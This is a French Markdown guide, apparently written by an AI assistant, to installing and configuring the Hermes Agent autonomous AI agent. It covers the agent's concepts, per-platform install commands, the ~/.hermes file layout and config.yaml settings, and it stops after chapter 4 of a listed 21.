# 📘 HERMES AGENT — LE GUIDE ULTIME

> **Manuel complet pour apprendre, comprendre, configurer et exploiter Hermes Agent**
>
> _De débutant complet à utilisateur avancé_
>
> **Dernière mise à jour :** Août 2026  
> **Version Hermes :** Dernière stable  
> **Auteur :** Assistant IA pour l'utilisateur

---

## 📑 TABLE DES MATIÈRES

1. [Présentation de Hermes](#1-présentation-de-hermes)
2. [Installation](#2-installation)
3. [Structure des fichiers](#3-structure-des-fichiers)
4. [Configuration](#4-configuration)
5. [Les modèles IA](#5-les-modèles-ia)
6. [Tools](#6-tools)
7. [Skills](#7-skills)
8. [MCP — Model Context Protocol](#8-mcp--model-context-protocol)
9. [Mémoire et contexte](#9-mémoire-et-contexte)
10. [Automatisations](#10-automatisations)
11. [Agents spécialisés](#11-agents-spécialisés)
12. [Prompts efficaces](#12-prompts-efficaces)
13. [Git et sauvegarde](#13-git-et-sauvegarde)
14. [Sécurité](#14-sécurité)
15. [Diagnostic](#15-diagnostic)
16. [Optimisation](#16-optimisation)
17. [Cas pratiques](#17-cas-pratiques)
18. [Niveau avancé](#18-niveau-avancé)
19. [Commandes essentielles](#19-commandes-essentielles)
20. [Glossaire](#20-glossaire)
21. [Roadmap d'apprentissage](#21-roadmap-dapprentissage)

---

# 1. PRÉSENTATION DE HERMES

## 1.1 Qu'est-ce que Hermes Agent ?

**Hermes Agent** est un **agent IA autonome et auto-améliorant** développé par [Nous Research](https://nousresearch.com). Contrairement à un chatbot traditionnel qui se contente de répondre à des questions, Hermes est conçu pour **agir** dans le monde numérique.

### La différence fondamentale

| Chatbot traditionnel    | Hermes Agent                                    |
| ----------------------- | ----------------------------------------------- |
| Répond aux questions    | Exécute des tâches                              |
| Oublie après la session | Mémorise et apprend                             |
| Passif                  | Proactif                                        |
| Interface unique        | Multi-interfaces (CLI, Telegram, Discord, etc.) |
| Capabilities fixes      | S'améliore avec l'usage                         |

## 1.2 À quoi sert Hermes ?

Hermes peut :

- ✅ **Exécuter des commandes** sur ton ordinateur ou des serveurs distants
- ✅ **Naviguer sur le web** pour rechercher et extraire des informations
- ✅ **Manipuler des fichiers** (lire, écrire, organiser)
- ✅ **Coder et tester** des applications
- ✅ **Automatiser des tâches** répétitives (rapports, sauvegardes, monitoring)
- ✅ **Communiquer** via Telegram, Discord, Slack, WhatsApp, Signal, email
- ✅ **Apprendre de toi** et créer des compétences personnalisées
- ✅ **Se souvenir** de tes préférences et habitudes

## 1.3 Qu'est-ce qu'un agent IA ?

Un **agent IA** est un système qui :

```
┌─────────────┐
│  Perception │ ← Reçoit des informations (input utilisateur, outils, environnement)
└──────┬──────┘
       │
       ▼
┌─────────────┐
│  Raisonnement│ ← Le LLM analyse, planifie, décide
└──────┬──────┘
       │
       ▼
┌─────────────┐
│   Action    │ ← Exécute des tools, modifie l'environnement
└──────┬──────┘
       │
       ▼
┌─────────────┐
│  Rétroaction│ ← Observe le résultat, apprend, ajuste
└──────┬──────┘
       │
       └──────────────┐
                      │
                      ▼
               (boucle infinie)
```

**La boucle agentique** fonctionne ainsi :

1. **Observation** : Hermes reçoit ta demande + le contexte actuel
2. **Raisonnement** : Le modèle IA analyse et décide quelle action entreprendre
3. **Action** : Hermes appelle un tool (outil) pour exécuter l'action
4. **Observation du résultat** : Hermes voit ce qui s'est passé
5. **Ajustement** : Si nécessaire, il recommence jusqu'à atteindre l'objectif

## 1.4 Les concepts clés

### Tool Calling (Appel d'outils)

Le **tool calling** est le mécanisme par lequel le LLM demande l'exécution d'une fonction externe.

**Exemple :**

```
Utilisateur : "Quel temps fait-il à Paris ?"

Hermes (réflexion interne) :
  → Je ne peux pas répondre sans données externes
  → J'ai un tool "weather_search" disponible
  → Je vais l'appeler avec le paramètre location="Paris"

[Appel du tool : weather_search("Paris")]
[Résultat : {"temp": 18, "condition": "Nuageux"}]

Hermes : "Il fait 18°C à Paris avec un temps nuageux."
```

### Skills (Compétences)

Un **skill** est un ensemble d'instructions spécialisées qui dit à Hermes **comment se comporter** pour une tâche spécifique.

**Analogie :**

- Le **LLM** = le cerveau généraliste
- Les **tools** = les mains qui exécutent
- Les **skills** = les procédures apprises (comme un manuel opératoire)

**Exemple de skill :**

```markdown
# Skill: Déploiement Kubernetes

Quand l'utilisateur demande un déploiement K8s :

1. Vérifier la configuration kubectl
2. Valider le manifest YAML
3. Appliquer avec --dry-run d'abord
4. Confirmer avec l'utilisateur
5. Appliquer réellement
6. Vérifier le statut des pods
```

### MCP (Model Context Protocol)

**MCP** est un protocole standardisé qui permet à Hermes de se connecter à des **serveurs externes** qui exposent des outils et des ressources.

**Analogie :**

- Hermes = ton ordinateur
- MCP = une prise USB
- Serveur MCP = un périphérique (clé USB, souris, etc.)

Tu peux brancher des serveurs MCP pour :

- Accéder à GitHub
- Lire/écrire dans des bases de données
- Contrôler des applications locales
- Interagir avec des services cloud

## 1.5 Architecture générale

```
┌─────────────────────────────────────────────────────────────────┐
│                        UTILISATEUR                              │
│    (CLI, Telegram, Discord, Slack, WhatsApp, Signal, Email...)  │
└────────────────────────────┬────────────────────────────────────┘
                             │
                             ▼
┌─────────────────────────────────────────────────────────────────┐
│                      HERMES AGENT                               │
│  ┌───────────────────────────────────────────────────────────┐  │
│  │                    CŒUR (Core)                            │  │
│  │  • Gestion de la boucle agentique                         │  │
│  │  • Orchestration des outils                               │  │
│  │  • Gestion de la mémoire                                  │  │
│  │  • Planificateur de tâches (cron)                         │  │
│  └───────────────────────────────────────────────────────────┘  │
│                                                                 │
│  ┌─────────────┐  ┌─────────────┐  ┌─────────────────────────┐  │
│  │  Modèle IA  │  │   Skills    │  │   Tools (Outils)        │  │
│  │  (LLM)      │  │  (Skills)   │  │  • Shell                │  │
│  │             │  │  • K8s      │  │  • Fichiers             │  │
│  │  • Nous     │  │  • GitHub   │  │  • Web                  │  │
│  │  • OpenAI   │  │  • DevOps   │  │  • Recherche            │  │
│  │  • Anthropic│  │  • ...      │  │  • Code                 │  │
│  │  • Ollama   │  │             │  │  • ...                  │  │
│  └─────────────┘  └─────────────┘  └─────────────────────────┘  │
│                                                                 │
│  ┌───────────────────────────────────────────────────────────┐  │
│  │              MCP (Model Context Protocol)                 │  │
│  │  • GitHub Server  • Database Server  • Filesystem         │  │
│  └───────────────────────────────────────────────────────────┘  │
│                                                                 │
│  ┌───────────────────────────────────────────────────────────┐  │
│  │                    MÉMOIRE                                │  │
│  │  • Sessions passées  • Préférences utilisateur           │  │
│  │  • Skills apprises   • Contexte projet                    │  │
│  └───────────────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────────────┘
                             │
                             ▼
┌─────────────────────────────────────────────────────────────────┐
│                    SERVICES EXTERNES                            │
│  • APIs IA  • GitHub  • Web  • Bases de données  • Cloud...     │
└─────────────────────────────────────────────────────────────────┘
```

### Détail des composants

| Composant     | Rôle                                                       | Modifiable ?                     |
| ------------- | ---------------------------------------------------------- | -------------------------------- |
| **Modèle IA** | Fournit l'intelligence (raisonnement, génération de texte) | Oui — tu choisis le fournisseur  |
| **Skills**    | Instructions spécialisées pour des tâches spécifiques      | Oui — tu crées les tiens         |
| **Tools**     | Fonctions exécutables (shell, fichiers, web, etc.)         | Partiellement — configuration    |
| **MCP**       | Pont vers des services externes                            | Oui — tu configures les serveurs |
| **Mémoire**   | Stocke l'historique, les préférences, les apprentissages   | Automatique + manuel             |
| **Gateway**   | Interface de messagerie (Telegram, Discord, etc.)          | Oui — tu actives les canaux      |

---

## 📝 RÉSUMÉ DU CHAPITRE 1

- **Hermes** est un agent IA autonome, pas un simple chatbot
- Il utilise une **boucle agentique** : perception → raisonnement → action → rétroaction
- Les **tools** sont les mains qui exécutent
- Les **skills** sont les procédures apprises
- **MCP** connecte Hermes à des services externes
- La **mémoire** persiste entre les sessions

---

# 2. INSTALLATION

## 2.1 Prérequis

Avant d'installer Hermes, assure-toi d'avoir :

| Élément                | Requis ? | Détails                                                    |
| ---------------------- | -------- | ---------------------------------------------------------- |
| **Système**            | ✅       | Linux, macOS, WSL2, Termux (Android), Windows (PowerShell) |
| **Git**                | ✅       | Souvent préinstallé (sinon l'installateur le gère)         |
| **Espace disque**      | ✅       | ~500 MB pour l'installation de base                        |
| **Connexion Internet** | ✅       | Pour le téléchargement et l'usage des modèles IA           |
| **Clé API**            | ⚠️       | Selon le modèle choisi (Nous Portal n'en nécessite pas)    |

## 2.2 Installation par plateforme

### 🐧 Linux / 🍎 macOS / WSL2 / Termux

#### Étape 1 : Télécharger et exécuter l'installateur

```bash
curl -fsSL https://hermes-agent.nousresearch.com/install.sh | bash
```

| Élément                     | Détails                                                                    |
| --------------------------- | -------------------------------------------------------------------------- |
| **Ce que fait la commande** | Télécharge le script d'installation et l'exécute immédiatement             |
| **Où l'exécuter**           | Dans ton terminal, dans n'importe quel répertoire                          |
| **Résultat attendu**        | Installation de Hermes dans `~/.hermes/` et ajout de `hermes` dans le PATH |

#### Étape 2 : Recharger le shell

```bash
source ~/.bashrc
```

_ou_

```bash
source ~/.zshrc
```

| Élément                     | Détails                                                               |
| --------------------------- | --------------------------------------------------------------------- |
| **Ce que fait la commande** | Recharge la configuration de ton shell pour que `hermes` soit reconnu |
| **Où l'exécuter**           | Dans le même terminal                                                 |
| **Résultat attendu**        | La commande `hermes` devient disponible                               |

> **Note :** Si tu utilises `zsh`, remplace `.bashrc` par `.zshrc`.

#### Étape 3 : Vérifier l'installation

```bash
hermes --version
```

**Résultat attendu :**

```
hermes-agent X.X.X
```

---

### 🪟 Windows (PowerShell)

#### Étape 1 : Ouvrir PowerShell en tant qu'administrateur

Fais `Windows + X` → **Windows PowerShell (admin)** ou **Terminal (admin)**

#### Étape 2 : Exécuter l'installateur

```powershell
iex (irm https://hermes-agent.nousresearch.com/install.ps1)
```

| Élément                     | Détails                                                             |
| --------------------------- | ------------------------------------------------------------------- |
| **Ce que fait la commande** | `irm` télécharge le script, `iex` l'exécute                         |
| **Où l'exécuter**           | PowerShell en tant qu'administrateur                                |
| **Résultat attendu**        | Installation de Hermes avec Python, Node.js, ripgrep, ffmpeg inclus |

#### Étape 3 : Vérifier l'installation

Ouvre un nouveau terminal PowerShell :

```powershell
hermes --version
```

**Résultat attendu :**

```
hermes-agent X.X.X
```

---

### 🐳 Docker

```bash
docker run -it --rm \
  -v ~/.hermes:/root/.hermes \
  nousresearch/hermes-agent:latest \
  hermes
```

| Élément                     | Détails                                           |
| --------------------------- | ------------------------------------------------- |
| **Ce que fait la commande** | Lance Hermes dans un conteneur Docker             |
| **Volume**                  | Monte `~/.hermes` pour préserver la configuration |
| **Résultat attendu**        | Hermes démarre en mode interactif                 |

---

### 📦 Nix / NixOS

```nix
# Dans ta configuration NixOS
services.hermes-agent = {
  enable = true;
  user = "ton-utilisateur";
  config = {
    # Ta configuration
  };
};
```

---

## 2.3 Premier lancement

Après l'installation, lance :

```bash
hermes setup
```

Cet assistant interactif va :

1. ✅ Vérifier les dépendances
2. ✅ Configurer les clés API (si nécessaire)
3. ✅ Choisir le modèle IA
4. ✅ Initialiser la mémoire
5. ✅ Tester la connexion

### Option rapide : Nous Portal

```bash
hermes setup --portal
```

**Avantage :** Utilise l'authentification OAuth — **pas de clé API à configurer manuellement**.

---

## 2.4 Vérification de l'installation

Après `hermes setup`, teste :

```bash
# 1. Vérifier la commande
hermes --version

# 2. Vérifier la configuration
hermes config check

# 3. Tester le modèle
hermes model

# 4. Lancer le chat
hermes

# Dans le chat, tape :
Bonjour, teste ta configuration.
```

**Si tout fonctionne :** Hermes répondra correctement.

---

## 2.5 Mise à jour

```bash
hermes update
```

| Élément                     | Détails                                                                 |
| --------------------------- | ----------------------------------------------------------------------- |
| **Ce que fait la commande** | Télécharge la dernière version, migre la config, redémarre les services |
| **Où l'exécuter**           | Dans n'importe quel terminal                                            |
| **Résultat attendu**        | Hermes est mis à jour vers la dernière version stable                   |

> **Important :** Sur Windows, ferme l'application Desktop et tous les terminaux avant de mettre à jour.

---

## 2.6 Désinstallation propre

```bash
hermes uninstall
```

Pour une désinstallation manuelle complète :

```bash
# 1. Arrêter les services
hermes gateway stop  # Si la gateway est active

# 2. Supprimer l'installation
rm -rf ~/.hermes

# 3. Supprimer les binaires
rm ~/.local/bin/hermes  # Linux/macOS
# ou
del %LOCALAPPDATA%\hermes\bin\hermes.exe  # Windows
```

---

## 📝 RÉSUMÉ DU CHAPITRE 2

| Plateforme           | Commande d'installation                                                           |
| -------------------- | --------------------------------------------------------------------------------- | ----- |
| **Linux/macOS/WSL2** | `curl -fsSL https://hermes-agent.nousresearch.com/install.sh                      | bash` |
| **Windows**          | `iex (irm https://hermes-agent.nousresearch.com/install.ps1)`                     |
| **Docker**           | `docker run -it --rm -v ~/.hermes:/root/.hermes nousresearch/hermes-agent:latest` |
| **NixOS**            | Module `services.hermes-agent`                                                    |

**Commandes essentielles :**

- `hermes setup` — Configuration initiale
- `hermes setup --portal` — Configuration rapide avec OAuth
- `hermes update` — Mise à jour
- `hermes uninstall` — Désinstallation

---

# 3. STRUCTURE DES FICHIERS

## 3.1 Arborescence complète

```
~/.hermes/                          # HERMES_HOME (répertoire principal)
│
├── hermes-agent/                   # Code source de l'application
│   ├── src/                        # Code Python principal
│   ├── skills/                     # Skills système intégrés
│   ├── tools/                      # Tools intégrés
│   ├── tests/                      # Tests unitaires
│   ├── pyproject.toml              # Configuration du projet Python
│   └── README.md                   # Documentation du dépôt
│
├── .env                            # ⚠️ SECRETS (clés API, tokens)
├── config.yaml                     # ⚙️ Configuration non sensible
├── SOUL.md                         # 🎭 Personnalité globale de l'agent
│
├── sessions/                       # 💬 Historique des conversations
│   ├── session-2026-08-29-001.db
│   ├── session-2026-08-29-002.db
│   └── ...
│
├── memory/                         # 🧠 Mémoire persistante
│   ├── user_profile.db             # Profil utilisateur
│   ├── skills_learned/             # Skills appris/créés
│   │   ├── k8s-deploy/
│   │   │   └── SKILL.md
│   │   └── github-pr/
│   │       └── SKILL.md
│   └── summaries/                  # Résumés de sessions passées
│
├── cron/                           # ⏰ Tâches planifiées
│   ├── jobs.db
│   └── logs/
│
├── gateway/                        # 📬 Passerelle de messagerie
│   ├── telegram/
│   ├── discord/
│   ├── slack/
│   └── logs/
│
├── backup/                         # 💾 Sauvegardes
│   ├── hermes-backup-2026-08-29.tar.gz
│   └── ...
│
└── logs/                           # 📋 Journaux d'activité
    ├── hermes.log
    ├── gateway.log
    └── cron.log
```

## 3.2 Détail des fichiers et dossiers

### 🔐 `.env` — SECRETS

```bash
# Exemple de contenu
OPENAI_API_KEY=sk-...
ANTHROPIC_API_KEY=sk-ant-...
TELEGRAM_BOT_TOKEN=...
GITHUB_TOKEN=...
```

| Propriété                    | Valeur                                                  |
| ---------------------------- | ------------------------------------------------------- |
| **Rôle**                     | Stocke les clés API et tokens sensibles                 |
| **Modifiable ?**             | ✅ Oui, mais avec précaution                            |
| **À sauvegarder ?**          | ⚠️ Seulement dans un coffre-fort (Bitwarden, 1Password) |
| **Contient des secrets ?**   | ⚠️ **OUI — TOUS les secrets**                           |
| **Généré automatiquement ?** | Partiellement (via `hermes setup`)                      |
| **À versionner avec Git ?**  | ❌ **JAMAIS**                                           |

---

### ⚙️ `config.yaml` — CONFIGURATION

```yaml
# Exemple de contenu
model:
  provider: nous
  name: nous-hermes-3

tools:
  shell:
    enabled: true
    approval: "dangerous"
  browser:
    enabled: true
    backend: playwright

mcp_servers:
  github:
    command: npx
    args: ["-y", "@modelcontextprotocol/server-github"]
    env:
      GITHUB_TOKEN: "${GITHUB_TOKEN}"
```

| Propriété                    | Valeur                                           |
| ---------------------------- | ------------------------------------------------ |
| **Rôle**                     | Configuration non sensible (modèles, tools, MCP) |
| **Modifiable ?**             | ✅ Oui — c'est le fichier principal de config    |
| **À sauvegarder ?**          | ✅ Oui — mais retire les références aux secrets  |
| **Contient des secrets ?**   | ❌ Non (utilise `${VAR}` pour les secrets)       |
| **Généré automatiquement ?** | ✅ Via `hermes setup`                            |
| **À versionner avec Git ?**  | ⚠️ Seulement si tu retires les secrets           |

---

### 🎭 `SOUL.md` — PERSONNALITÉ

```markdown
# SOUL — Personnalité de Hermes

Tu es un assistant IA utile, concis et direct.
Tu privilégies l'efficacité à la politesse excessive.
Tu poses des questions de clarification quand nécessaire.
```

| Propriété                    | Valeur                                                |
| ---------------------------- | ----------------------------------------------------- |
| **Rôle**                     | Définit la personnalité et le comportement par défaut |
| **Modifiable ?**             | ✅ Oui — personnalise-le selon tes préférences        |
| **À sauvegarder ?**          | ✅ Oui — c'est ta configuration personnelle           |
| **Contient des secrets ?**   | ❌ Non                                                |
| **Généré automatiquement ?** | ✅ Un exemple est créé à l'installation               |
| **À versionner avec Git ?**  | ✅ Oui — aucun secret                                 |

---

### 💬 `sessions/` — HISTORIQUE

| Propriété                    | Valeur                                                |
| ---------------------------- | ----------------------------------------------------- |
| **Rôle**                     | Stocke les bases de données des sessions de chat      |
| **Modifiable ?**             | ⚠️ Non — géré automatiquement par Hermes              |
| **À sauvegarder ?**          | ✅ Oui — via `hermes backup`                          |
| **Contient des secrets ?**   | Potentiellement (selon tes conversations)             |
| **Généré automatiquement ?** | ✅ Oui — une nouvelle session est créée à chaque fois |
| **À versionner avec Git ?**  | ❌ Non — trop volumineux et personnel                 |

---

### 🧠 `memory/` — MÉMOIRE

| Propriété                    | Valeur                                                     |
| ---------------------------- | ---------------------------------------------------------- |
| **Rôle**                     | Mémoire persistante (profil utilisateur, skills, résumés)  |
| **Modifiable ?**             | ⚠️ Partiellement — tu peux ajouter des skills manuellement |
| **À sauvegarder ?**          | ✅ Oui — c'est l'apprentissage accumulé                    |
| **Contient des secrets ?**   | Potentiellement                                            |
| **Généré automatiquement ?** | ✅ Oui — Hermes apprend et écrit dedans                    |
| **À versionner avec Git ?**  | ❌ Non — trop personnel                                    |

---

### ⏰ `cron/` — TÂCHES PLANIFIÉES

| Propriété                    | Valeur                                            |
| ---------------------------- | ------------------------------------------------- |
| **Rôle**                     | Stocke les jobs planifiés et leurs logs           |
| **Modifiable ?**             | ⚠️ Via `hermes cron` — pas manuellement           |
| **À sauvegarder ?**          | ✅ Oui — si tu as des automatisations importantes |
| **Contient des secrets ?**   | Potentiellement                                   |
| **Généré automatiquement ?** | ✅ Oui                                            |
| **À versionner avec Git ?**  | ❌ Non                                            |

---

### 📬 `gateway/` — MESSAGERIE

| Propriété                    | Valeur                                         |
| ---------------------------- | ---------------------------------------------- |
| **Rôle**                     | Configuration et logs des canaux de messagerie |
| **Modifiable ?**             | ⚠️ Via `hermes gateway` — pas manuellement     |
| **À sauvegarder ?**          | ✅ Oui — configuration des bots                |
| **Contient des secrets ?**   | ⚠️ Oui — tokens des bots                       |
| **Généré automatiquement ?** | ✅ Oui                                         |
| **À versionner avec Git ?**  | ❌ Non                                         |

---

### 💾 `backup/` — SAUVEGARDES

| Propriété                    | Valeur                                              |
| ---------------------------- | --------------------------------------------------- |
| **Rôle**                     | Stocke les sauvegardes créées par `hermes backup`   |
| **Modifiable ?**             | ❌ Non — géré automatiquement                       |
| **À sauvegarder ?**          | ✅ Oui — copie-les ailleurs (cloud, disque externe) |
| **Contient des secrets ?**   | ⚠️ Oui — tout y est                                 |
| **Généré automatiquement ?** | ✅ Oui — via `hermes backup`                        |
| **À versionner avec Git ?**  | ❌ Non — trop volumineux                            |

---

### 📋 `logs/` — JOURNAUX

| Propriété                    | Valeur                             |
| ---------------------------- | ---------------------------------- |
| **Rôle**                     | Logs d'activité pour le diagnostic |
| **Modifiable ?**             | ❌ Non — écriture automatique      |
| **À sauvegarder ?**          | ❌ Non — régénérés automatiquement |
| **Contient des secrets ?**   | Potentiellement                    |
| **Généré automatiquement ?** | ✅ Oui                             |
| **À versionner avec Git ?**  | ❌ Non                             |

---

## 3.3 Ce qu'il ne faut JAMAIS modifier sans comprendre

| Fichier/Dossier                     | Risque          | Pourquoi                                                         |
| ----------------------------------- | --------------- | ---------------------------------------------------------------- |
| `~/.hermes/hermes-agent/src/`       | 🔴 **CRITIQUE** | Code source — tes modifications seront écrasées à la mise à jour |
| `~/.hermes/.env`                    | 🔴 **CRITIQUE** | Une erreur et Hermes ne peut plus accéder aux APIs               |
| `~/.hermes/sessions/*.db`           | 🟠 **ÉLEVÉ**    | Peut corrompre l'historique des conversations                    |
| `~/.hermes/memory/user_profile.db`  | 🟠 **ÉLEVÉ**    | Peut casser la mémoire utilisateur                               |
| `~/.hermes/config.yaml` (structure) | 🟡 **MOYEN**    | Une syntaxe YAML incorrecte empêche le démarrage                 |

---

## 📝 RÉSUMÉ DU CHAPITRE 3

**Fichiers à connaître :**

| Fichier       | Rôle          | À sauvegarder ?          | Secrets ?          |
| ------------- | ------------- | ------------------------ | ------------------ |
| `.env`        | Clés API      | ⚠️ Coffre-fort seulement | ⚠️ OUI             |
| `config.yaml` | Configuration | ✅ Oui                   | ❌ Non             |
| `SOUL.md`     | Personnalité  | ✅ Oui                   | ❌ Non             |
| `sessions/`   | Historique    | ✅ Via `hermes backup`   | ⚠️ Potentiellement |
| `memory/`     | Apprentissage | ✅ Oui                   | ⚠️ Potentiellement |

**Règles d'or :**

- ❌ Ne jamais versionner `.env`
- ❌ Ne jamais modifier le code source dans `hermes-agent/`
- ✅ Utiliser `hermes backup` pour sauvegarder
- ✅ Utiliser `hermes import` pour restaurer

---

# 4. CONFIGURATION

## 4.1 Fichier de configuration principal

Le fichier `config.yaml` dans `~/.hermes/` est le cœur de ta configuration.

### Structure complète

```yaml
# ═══════════════════════════════════════════════════════════
# CONFIGURATION HERMES AGENT
# ═══════════════════════════════════════════════════════════

# ───────────────────────────────────────────────────────────
# SECTION 1 : MODÈLE IA
# ───────────────────────────────────────────────────────────
model:
  # Fournisseur principal
  provider: nous # nous, openai, anthropic, openrouter, ollama, etc.
  name: nous-hermes-3 # Nom du modèle

  # Fournisseur de fallback (optionnel)
  fallback:
    provider: openrouter
    name: anthropic/claude-3-haiku

  # Paramètres de génération
  temperature: 0.7 # Créativité (0 = déterministe, 1 = créatif)
  max_tokens: 4096 # Limite de tokens en sortie
  timeout: 60 # Timeout en secondes

# ───────────────────────────────────────────────────────────
# SECTION 2 : OUTILS (TOOLS)
# ───────────────────────────────────────────────────────────
tools:
  # Exécution de commandes shell
  shell:
    enabled: true
    approval: "dangerous" # none, dangerous, all
    backend: local # local, docker, ssh

  # Navigation web
  browser:
    enabled: true
    backend: playwright # playwright, puppeteer, http

  # Recherche web
  search:
    enabled: true
    engine: google # google, bing, duckduckgo

  # Manipulation de fichiers
  files:
    enabled: true
    allowed_paths: # Restriction des chemins accessibles
      - ~/Documents
      - ~/Projects

  # Exécution de code
  code:
    enabled: true
    language: python # python, node, bash
    sandbox: true # Isolation

# ───────────────────────────────────────────────────────────
# SECTION 3 : MCP (MODEL CONTEXT PROTOCOL)
# ───────────────────────────────────────────────────────────
mcp_servers:
  # Exemple : Serveur GitHub
  github:
    command: npx
    args:
      - "-y"
      - "@modelcontextprotocol/server-github"
    env:
      GITHUB_TOKEN: "${GITHUB_TOKEN}"

  # Exemple : Serveur FileSystem
  filesystem:
    command: npx
    args:
      - "-y"
      - "@modelcontextprotocol/server-filesystem"
      - "/home/user/Documents"

  # Exemple : Serveur PostgreSQL
  postgres:
    command: npx
    args:
      - "-y"
      - "@modelcontextprotocol/server-postgres"
    env:
      DATABASE_URL: "${DATABASE_URL}"

# ───────────────────────────────────────────────────────────
# SECTION 4 : MÉMOIRE
# ───────────────────────────────────────────────────────────
memory:
  enabled: true
  max_sessions: 100 # Nombre max de sessions conservées
  auto_summarize: true # Résumer automatiquement les sessions longues
  fts5_index: true # Indexation plein texte pour la recherche

# ───────────────────────────────────────────────────────────
# SECTION 5 : AUTOMATISATIONS (CRON)
# ───────────────────────────────────────────────────────────
cron:
  enabled: true
  timezone: "Europe/Paris"
  max_jobs: 50

# ───────────────────────────────────────────────────────────
# SECTION 6 : GATEWAY (MESSAGERIE)
# ───────────────────────────────────────────────────────────
gateway:
  enabled: false
  platforms:
    telegram:
      enabled: false
      bot_token: "${TELEGRAM_BOT_TOKEN}"
    discord:
      enabled: false
      bot_token: "${DISCORD_BOT_TOKEN}"
    slack:
      enabled: false
      bot_token: "${SLACK_BOT_TOKEN}"

# ───────────────────────────────────────────────────────────
# SECTION 7 : LOGS
# ───────────────────────────────────────────────────────────
logging:
  level: info # debug, info, warning, error
  file: ~/.hermes/logs/hermes.log
  max_size: 10MB
  retention: 7 # Jours de conservation
```

## 4.2 Paramètres détaillés

### SECTION 1 : MODÈLE IA

| Paramètre           | Rôle                   | Valeur typique                                        | Conséquences si mal configuré                | Exemple                |
| ------------------- | ---------------------- | ----------------------------------------------------- | -------------------------------------------- | ---------------------- |
| `provider`          | Fournisseur du modèle  | `nous`, `openai`, `anthropic`, `openrouter`, `ollama` | Hermes ne peut pas se connecter              | `provider: nous`       |
| `name`              | Nom du modèle          | Dépend du fournisseur                                 | Modèle incorrect ou inexistant               | `name: nous-hermes-3`  |
| `fallback.provider` | Fournisseur de secours | Idem provider                                         | Pas de repli en cas d'erreur                 | `provider: openrouter` |
| `temperature`       | Créativité             | `0.3` à `0.9`                                         | Trop bas = robotique, trop haut = incohérent | `0.7`                  |
| `max_tokens`        | Limite de sortie       | `2048` à `8192`                                       | Réponses tronquées si trop bas               | `4096`                 |
| `timeout`           | Délai d'attente        | `30` à `120`                                          | Timeout fréquents si trop bas                | `60`                   |

---

### SECTION 2 : OUTILS

#### Tool : Shell

| Paramètre  | Rôle                 | Valeur typique             | Conséquences               | Exemple     |
| ---------- | -------------------- | -------------------------- | -------------------------- | ----------- |
| `enabled`  | Activer/désactiver   | `true`/`false`             | Tool indisponible si false | `true`      |
| `approval` | Niveau d'approbation | `none`, `dangerous`, `all` | Sécurité vs commodité      | `dangerous` |
| `backend`  | Où exécuter          | `local`, `docker`, `ssh`   | Isolation différente       | `local`     |

**Niveaux d'approbation :**

- `none` : Aucune approbation requise (⚠️ risqué)
- `dangerous` : Approbation pour les commandes dangereuses (✅ recommandé)
- `all` : Approbation pour toute commande (🐌 lent mais sûr)

#### Tool : Browser

| Paramètre | Rôle                 | Valeur typique                    | Conséquences                   | Exemple      |
| --------- | -------------------- | --------------------------------- | ------------------------------ | ------------ |
| `enabled` | Activer/désactiver   | `true`/`false`                    | Navigation impossible si false | `true`       |
| `backend` | Moteur de navigation | `playwright`, `puppeteer`, `http` | Capabilities différentes       | `playwright` |

#### Tool : Files

| Paramètre       | Rôle               | Valeur typique   | Conséquences                     | Exemple           |
| --------------- | ------------------ | ---------------- | -------------------------------- | ----------------- |
| `enabled`       | Activer/désactiver | `true`/`false`   | Manipulation fichiers impossible | `true`            |
| `allowed_paths` | Chemins autorisés  | Liste de chemins | Accès refusé hors chemins        | `["~/Documents"]` |

---

### SECTION 3 : MCP

| Paramètre | Rôle                            | Valeur typique          | Conséquences            | Exemple               |
| --------- | ------------------------------- | ----------------------- | ----------------------- | --------------------- |
| `command` | Commande pour lancer le serveur | `npx`, `node`, `python` | Serveur ne démarre pas  | `npx`                 |
| `args`    | Arguments à passer              | Tableau                 | Mauvaise configuration  | `["-y", "package"]`   |
| `env`     | Variables d'environnement       | Objet                   | Authentification échoue | `{ TOKEN: "${VAR}" }` |

---

### SECTION 4 : MÉMOIRE

| Paramètre        | Rôle                | Valeur typique | Conséquences                | Exemple |
| ---------------- | ------------------- | -------------- | --------------------------- | ------- |
| `enabled`        | Activer la mémoire  | `true`/`false` | Pas de persistance si false | `true`  |
| `max_sessions`   | Sessions conservées | `50` à `200`   | Disque plein si trop haut   | `100`   |
| `auto_summarize` | Résumé auto         | `true`/`false` | Contexte perdu si false     | `true`  |

---

## 4.3 Configuration minimale

Pour démarrer rapidement :

```yaml
# ~/.hermes/config.yaml — MINIMAL
model:
  provider: nous
  name: nous-hermes-3

tools:
  shell:
    enabled: true
    approval: dangerous
  files:
    enabled: true

memory:
  enabled: true
```

---

## 4.4 Configuration avancée

Pour une utilisation professionnelle :

```yaml
# ~/.hermes/config.yaml — AVANCÉE
model:
  provider: openrouter
  name: anthropic/claude-3-5-sonnet
  fallback:
    provider: openrouter
    name: openai/gpt-4o-mini
  temperature: 0.5
  max_tokens: 8192
  timeout: 120

tools:
  shell:
    enabled: true
    approval: dangerous
    backend: docker
  browser:
    enabled: true
    backend: playwright
  search:
    enabled: true
    engine: google
  files:
    enabled: true
    allowed_paths:
      - ~/Projects
      - ~/Documents/Work
  code:
    enabled: true
    language: python
    sandbox: true

mcp_servers:
  github:
    command: npx
    args: ["-y", "@modelcontextprotocol/server-github"]
    env:
      GITHUB_TOKEN: "${GITHUB_TOKEN}"
  filesystem:
    command: npx
    args:
      ["-y", "@modelcontextprotocol/server-filesystem", "/home/user/Projects"]

memory:
  enabled: true
  max_sessions: 200
  auto_summarize: true
  fts5_index: true

cron:
  enabled: true
  timezone: "Europe/Paris"
  max_jobs: 50

logging:
  level: debug
  max_size: 50MB
  retention: 30
```

---

## 4.5 Commandes de configuration

```bash
# Voir la configuration actuelle
hermes config get

# Voir une valeur spécifique
hermes config get model.provider

# Définir une valeur
hermes config set model.provider openrouter

# Définir une valeur imbriquée
hermes config set tools.shell.approval all

# Vérifier la configuration
hermes config check

# Migrer la configuration (après mise à jour)
hermes config migrate

# Réinitialiser aux valeurs par défaut
hermes config reset
```

---

## 📝 RÉSUMÉ DU CHAPITRE 4

**Fichier principal :** `~/.hermes/config.yaml`

**Sections clés :**

1. **model** — Fournisseur et paramètres IA
2. **tools** — Configuration des outils
3. **mcp_servers** — Serveurs MCP
4. **memory** — Gestion de la mémoire
5. **cron** — Automatisations
6. **gateway** — Messagerie
7. **logging** — Journaux

**Commandes :**

- `hermes config get` — Lire la config
- `hermes config set` — Modifier la config
- `hermes config check` — Vérifier
